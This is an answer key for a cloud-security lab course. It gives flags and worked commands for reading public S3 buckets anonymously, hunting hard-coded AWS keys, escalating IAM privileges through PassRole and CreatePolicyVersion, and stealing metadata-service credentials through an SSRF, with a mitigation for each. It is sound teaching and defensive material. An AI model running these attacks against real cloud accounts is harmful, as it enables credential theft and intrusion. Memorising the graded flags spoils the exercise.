# Answers: Offensive Cloud Fundamentals

Course: SEC-100 (Cybersecurity Essentials) · Module 22 · Level 100

Worked solutions for every lab exercise, with the reasoning and the dead ends worth knowing. Output
below was produced against the lab in `../lab/`. Both the LocalStack and the offline (`s3sim.py`) paths
give identical flags. The flags are:

- **Public-bucket flag:** `SEC100{public_bucket_read_by_anyone}`
- **Secret-hunt flag:** `SEC100{hardcoded_key_in_source}`
- **IMDS flag:** `SEC100{imds_creds_stolen_via_ssrf}`
- **Leaked AWS key id:** `AKIAZ7EXAMPLE9QWERTY1`
- **IAM privesc path:** `ci-deploy-role.json`, actions `iam:PassRole` **+** `iam:CreatePolicyVersion`
  (and `iam:PassRole` + `lambda:CreateFunction`/`lambda:InvokeFunction`), all on `Resource: "*"`.

Bring the lab up first (LocalStack path):

```bash
cd ../lab
docker compose up -d
export AWS_ACCESS_KEY_ID=test AWS_SECRET_ACCESS_KEY=test AWS_DEFAULT_REGION=us-east-1
bash seed.sh
```

Throughout, `AWS="aws --endpoint-url=http://localhost:4566"` is used as shorthand. The offline
equivalent of each S3 command is shown too.

---

## Exercise 1 — Enumerate the storage footprint

```console
$ $AWS --no-sign-request s3 ls s3://billingco-public-web/
2026-12-16 10:00:00         56 index.html
$ $AWS --no-sign-request s3 ls s3://billingco-backups/
                           PRE db/
                           PRE reports/
$ $AWS --no-sign-request s3 ls s3://billingco-private-logs/
An error occurred (AccessDenied) when calling the ListObjectsV2 operation: Access Denied
```

Offline equivalent:

```console
$ python3 -I s3sim.py status
BUCKET                     PUBLIC?  OBJECTS
billingco-public-web       YES      1
billingco-backups          YES      2
billingco-private-logs     no       1
$ python3 -I s3sim.py ls billingco-backups --anonymous
db/db-backup-2026-11.sql.txt
reports/quarterly-report.csv
$ python3 -I s3sim.py ls billingco-private-logs --anonymous
AccessDenied (403): anonymous ListBucket on 'billingco-private-logs' is denied
```

**Reasoning:** `--no-sign-request` (real CLI) / `--anonymous` (simulator) sends the request with **no
credentials** — exactly what any internet user can do. Two buckets answer; `billingco-private-logs`
returns `AccessDenied`. That contrast *is* the lesson: public vs private is a policy/config decision, and
the attacker simply tries all three. `billingco-public-web` answering is fine (it is a static site);
`billingco-backups` answering is the problem, because its names (`db/`, `reports/`) scream "internal".

**Dead ends worth knowing:** `aws s3 ls` with *no* `--no-sign-request` and no real credentials errors
differently (it tries to sign). And anonymous `s3 ls` with no bucket (list *all* buckets) is not allowed
to anonymous callers in real AWS — attackers discover bucket **names** by guessing/recon, not by listing
the account. The lab hands you the three candidate names to model that recon step.

## Exercise 2 — Read the misconfigured public bucket

```console
$ $AWS --no-sign-request s3 cp s3://billingco-backups/reports/quarterly-report.csv -
region,quarter,revenue_usd,notes
emea,Q1,184000,internal-only draft
...
# PUBLIC-BUCKET FLAG: SEC100{public_bucket_read_by_anyone}
```

Offline equivalent:

```console
$ python3 -I s3sim.py cat s3://billingco-backups/reports/quarterly-report.csv --anonymous | tail -2
# --no-sign-request (no credentials), the bucket is misconfigured as public.
# PUBLIC-BUCKET FLAG: SEC100{public_bucket_read_by_anyone}
```

**Flag:** `SEC100{public_bucket_read_by_anyone}`

**Reasoning:** the bucket has a policy allowing `s3:GetObject` to `Principal: "*"` (everyone), so the
object reads with no credentials. Look at it directly:

```console
$ $AWS s3api get-bucket-policy --bucket billingco-backups --query Policy --output text
{"Version":"2012-10-17","Statement":[{"Sid":"PublicReadEveryone","Effect":"Allow",
 "Principal":"*","Action":"s3:GetObject","Resource":"arn:aws:s3:::billingco-backups/*"}]}
```

The `"Principal":"*"` + `"Effect":"Allow"` pair is the entire vulnerability. No exploit, no CVE — a
configuration mistake. (The fix is in Exercise 6.)

## Exercise 3 — Hunt for secrets

**(a) Secret in the public backup object:**

```console
$ $AWS --no-sign-request s3 cp s3://billingco-backups/db/db-backup-2026-11.sql.txt - | grep -iE 'password|AKIA|SEC100'
--   host=app-db.internal  user=backup_svc  password=Sup3r-Backup-2026!
--   AWS_ACCESS_KEY_ID=AKIAZ7EXAMPLE9QWERTY1
-- SECRET-HUNT FLAG: SEC100{hardcoded_key_in_source}
```

**(b) Secrets in the leaked repo:**

```console
$ grep -rniE 'AKIA[0-9A-Z]{16}|aws_secret|password|secret|token' leaked-repo
leaked-repo/config.py:14:AWS_ACCESS_KEY_ID = "AKIAZ7EXAMPLE9QWERTY1"
leaked-repo/config.py:15:AWS_SECRET_ACCESS_KEY = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
leaked-repo/config.py:18:STRIPE_API_KEY = "sk_live_EXAMPLE_not_a_real_key_000000000000"
leaked-repo/deploy.sh:6:export AWS_ACCESS_KEY_ID="AKIAZ7EXAMPLE9QWERTY1"
```

**Flag:** `SEC100{hardcoded_key_in_source}` · **Leaked key id:** `AKIAZ7EXAMPLE9QWERTY1`

**Reasoning:** the backup dump leaked both a DB password *and* an AWS key in its header — a real pattern
where automation stamps credentials into artifacts. The repo repeats the same mistake: credentials
hard-coded in `config.py` and `deploy.sh` instead of being read from the environment or a secrets
manager. The `AKIA...` prefix marks a **long-lived** AWS access key id (temporary creds start `ASIA...`);
a single such key is a valid, non-expiring cloud login until someone revokes it. This is why bots scan
public GitHub for `AKIA[0-9A-Z]{16}` within minutes of a push.

**Dead end:** the keys here are deliberately fake (`EXAMPLE`), so they will not authenticate against real
AWS — which is the point: never test leaked keys against a real account. In an authorised engagement you
would validate scope first, then run `aws sts get-caller-identity` to see *which* identity a key is and
`aws iam list-attached-user-policies` to see what it can do.

## Exercise 4 — Find the IAM privilege-escalation path

Read the three files:

- `policies/readonly-auditor.json` — only `Get*`/`List*`/`Describe*` actions. Read-only; cannot change
  anything. **Not** a privesc path.
- `policies/s3-app-writer.json` — `s3:GetObject/PutObject/ListBucket` scoped to one bucket ARN. Does its
  job and nothing more. **Not** a privesc path (and note it is correctly scoped to a `Resource`, not
  `"*"`).
- `policies/ci-deploy-role.json` — **the privesc path.**

```json
"Action": [ "...", "lambda:CreateFunction", "lambda:InvokeFunction",
            "iam:PassRole", "iam:CreatePolicyVersion" ],
"Resource": "*"
```

**Answer to record in `findings.txt`:** `ci-deploy-role.json`, path = **`iam:PassRole` +
`iam:CreatePolicyVersion`** (on `Resource: "*"`).

**Reasoning — two independent escalations in one policy:**

1. **`iam:CreatePolicyVersion` on `*`.** The identity can create a new *default version* of **its own**
   attached policy, rewriting it to `"Action":"*","Resource":"*"`. It literally grants itself full admin
   by editing its own permissions. One call, game over.
2. **`iam:PassRole` + `lambda:CreateFunction`/`lambda:InvokeFunction`.** The identity can create a Lambda
   function and **pass a more-powerful role** to it, then invoke it to run code *as that role*. If an
   admin role is passable, the identity inherits admin. (The same pattern works with EC2, Glue, etc. —
   `PassRole` is dangerous whenever paired with a "run something as a role" action.)

Both need the broad `Resource: "*"`. The fix (Ex 6) is to remove these actions or scope them tightly.

**Dead end:** beginners flag `lambda:InvokeFunction` *alone* as the danger — it is not; invoking a
function you already control is normal. The danger is the **combination** that lets you attach a *better*
role (`PassRole`) or rewrite your *own* policy (`CreatePolicyVersion`). Privesc is almost always a
**combination** of permissions, not one scary-looking action.

## Exercise 5 — SSRF → IMDS credential theft

Terminals A and B (leave running):

```console
$ python3 -I imds_mock.py
[imds] mock metadata service on http://127.0.0.1:8169  mode=IMDSv1 (vulnerable)
$ python3 -I ssrf_app.py
[ssrf-app] vulnerable preview service on http://127.0.0.1:8170
```

Terminal C — first find the role name, then steal its credentials **through the app**:

```console
$ curl -s 'http://127.0.0.1:8170/fetch?url=http://127.0.0.1:8169/latest/meta-data/iam/security-credentials/'
[fetched by server]
app-s3-role

$ curl -s 'http://127.0.0.1:8170/fetch?url=http://127.0.0.1:8169/latest/meta-data/iam/security-credentials/app-s3-role'
[fetched by server]
{
  "Code": "Success",
  "AccessKeyId": "ASIAEXAMPLESTOLEN0001",
  "SecretAccessKey": "ZmFrZS1zZWNyZXQtRE8tTk9ULVVTRS1leGFtcGxlMDAw",
  "Token": "IMDS-SESSION-TOKEN::SEC100{imds_creds_stolen_via_ssrf}",
  "Expiration": "2026-12-31T23:59:59Z",
  ...
}
```

**Flag:** `SEC100{imds_creds_stolen_via_ssrf}`

**Reasoning:** the app's `/fetch?url=` feature performs a **server-side** HTTP request to any URL you
give it — a Server-Side Request Forgery. Because the request originates *on the server*, it can reach the
metadata service (`169.254.169.254` in reality; `127.0.0.1:8169` in the lab) that only on-host code is
supposed to reach. In IMDSv1 a single unauthenticated `GET` returns the attached role's **temporary
credentials** (`ASIA...` + secret + session token). You now hold the VM role's keys and could call the
cloud API *as that role* — the exact chain behind a very large 2019 cloud breach.

The notice `[fetched by server]` in the output is your proof the server made the request, not you. Note
you can also hit the metadata service *directly* (`curl http://127.0.0.1:8169/...`) — that models code
already running on the box; the SSRF is what lets an **external** attacker trigger it.

**Dead end:** pointing the app at an external URL fails on purpose — `lab guard: this demo only fetches
local/link-local URLs`. That guard exists only to keep the lab offline; it is **not** the SSRF fix (the
real fix is allowlisting + blocking metadata IPs, and IMDSv2 — Exercise 6).

## Exercise 6 — Capstone: prove the mitigations and report

**1. IMDSv2 defeats the SSRF.** Restart the metadata service in IMDSv2 mode and repeat the attack:

```console
$ python3 -I imds_mock.py --require-token
[imds] mock metadata service on http://127.0.0.1:8169  mode=IMDSv2 (token required - mitigated)

$ curl -s -o /dev/null -w "%{http_code}\n" \
    'http://127.0.0.1:8170/fetch?url=http://127.0.0.1:8169/latest/meta-data/iam/security-credentials/app-s3-role'
401
```

*Why it now fails:* IMDSv2 requires the caller to first obtain a session token with a `PUT` to
`/latest/api/token` and then send that token as a header on every `GET`. A simple `?url=` SSRF can only
make the server issue a plain `GET` — it cannot perform the `PUT` handshake or attach the token header —
so the metadata service rejects it with `401`. Setting the metadata **hop limit to 1** adds a second
layer: the response cannot traverse a proxy/container hop out to the attacker.

**2. Public storage (Ex 1–3).** Turn on account-level **Block Public Access**, and **remove** the
bucket-policy statement with `"Principal": "*"` / `"Effect": "Allow"`. Grant read only to specific
identities. Verify the fix by re-running the Exercise-2 anonymous read and getting `AccessDenied`.

**3. Leaked key (Ex 3).** **Revoke/rotate the key immediately** and stop storing credentials in source or
artifacts: read them from a **secrets manager** / environment at runtime, add pre-commit secret scanning
(gitleaks/git-secrets), and prefer short-lived role credentials over long-lived `AKIA...` keys.

**4. IAM privesc (Ex 4).** Apply **least privilege**: remove `iam:CreatePolicyVersion` and the
`iam:PassRole` + Lambda-create combo from `ci-deploy-role.json` (or scope `PassRole` to a single,
minimal role ARN and drop the `"Resource": "*"`). Add access reviews and an access-analyzer to catch
such grants before an attacker does.

> **Fix-this-first judgement:** the **leaked long-lived key** and the **public bucket** are the two that
> need no further steps to abuse (a key is instant account access; a public bucket is instant data loss),
> so they are the top priorities. The privesc policy requires the attacker to already hold that
> identity; IMDSv1 requires an SSRF to exist first. All four should be fixed, but close the free doors
> first.

### Grade yourself

```console
$ python3 -I check.py
[PASS] Ex2  public-bucket flag
[PASS] Ex3  secret-hunt flag
[PASS] Ex3  leaked access key
[PASS] Ex4  IAM privesc policy file
[PASS] Ex4  IAM privesc actions
[PASS] Ex5  IMDS stolen-creds flag

6/6 checks passed.
```

---

## Self-check quiz

1. Name the three structural ways attacking the cloud differs from attacking on-prem.
2. What does `--no-sign-request` (AWS CLI) mean, and why does it matter to an attacker?
3. A bucket policy contains `"Effect": "Allow", "Principal": "*", "Action": "s3:GetObject"`. What is
   wrong, and what is the fix?
4. You find a key beginning `AKIA...` in a repo and another beginning `ASIA...` in a metadata response.
   What is the difference, and which is the bigger long-term liability?
5. Why is `iam:PassRole` dangerous, and what must it be combined with to escalate privileges?
6. Explain the SSRF → IMDS attack chain in one or two sentences.
7. Exactly how does IMDSv2 defeat that SSRF chain?
8. What is the difference between the cloud **control plane** and **data plane**, and why does an
   attacker care about the control plane?
9. Give the single best source of detection for cloud attacks, and name two high-signal events it would
   show.
10. The module's one-sentence thesis: what dominates cloud risk?

### Answers

1. **Identity is the perimeter** (every action is an authenticated, IAM-authorised API call, so a valid
   credential matters more than network location); the **control plane is separate from the data plane**
   (you can attack the management API, not just the workload); and **everything is API-driven** — fully
   enumerable/scriptable for the attacker, and fully **loggable** for the defender.
2. It sends the request with **no credentials / no signature** — an anonymous request. It matters because
   it tells the attacker instantly whether a bucket (or other resource) is readable by *anyone* on the
   internet, with no account at all.
3. `Principal: "*"` + `Allow` makes the object readable by **everyone** (anonymous public access). Fix:
   remove that statement, grant read to specific identities only, and enable account-level **Block Public
   Access** so such a policy cannot take effect.
4. `AKIA...` is a **long-lived** access key that never expires until revoked; `ASIA...` is a **temporary**
   credential (comes with a session token and an expiry, e.g. from a role/metadata). The long-lived
   `AKIA...` key is the bigger liability — it keeps working indefinitely, which is why leaked ones are so
   damaging.
5. `iam:PassRole` lets an identity attach a role to a resource. Alone it does nothing, but combined with a
   **"run something as a role" action** (e.g. `lambda:CreateFunction`+`InvokeFunction`, `ec2:RunInstances`)
   the identity can pass a **more-powerful role** to a resource it controls and inherit that role's
   permissions — escalating to, potentially, admin.
6. A web app has a feature that fetches a URL you supply (SSRF). The attacker makes the server fetch the
   instance **metadata** URL (`169.254.169.254`), which returns the VM role's temporary credentials, and
   the server hands those credentials back to the attacker — who can then call the cloud API as that role.
7. IMDSv2 requires a **session-token handshake**: a `PUT` to `/latest/api/token` to get a token, then that
   token as a header on every `GET`. A basic SSRF can only trigger a plain `GET`, not the `PUT` or the
   custom header, so the metadata service rejects it (401). A **hop limit of 1** further stops the
   response leaving the host.
8. The **control plane** is the management API (create/delete resources, change IAM, read secrets, make
   storage public), governed by IAM; the **data plane** is the workload itself (web requests, SQL, object
   reads). The attacker cares about the control plane because enough permission there lets them
   reconfigure the whole environment — grant themselves access, snapshot disks, read secrets — often
   without touching the workload at all.
9. **Audit logging** (AWS CloudTrail / Azure Activity Log / GCP Cloud Audit Logs), because every action is
   an API call it can record. High-signal events: anonymous/`--no-sign-request` reads of sensitive
   storage, a credential used from a new IP/country, `iam:CreatePolicyVersion` or other policy changes,
   `AssumeRole` chaining, and metadata credentials used **off** their instance.
10. **Misconfiguration and identity** dominate cloud risk — the platforms are rarely broken by novel
    exploits; what gets breached is how organisations configure and grant access to them.
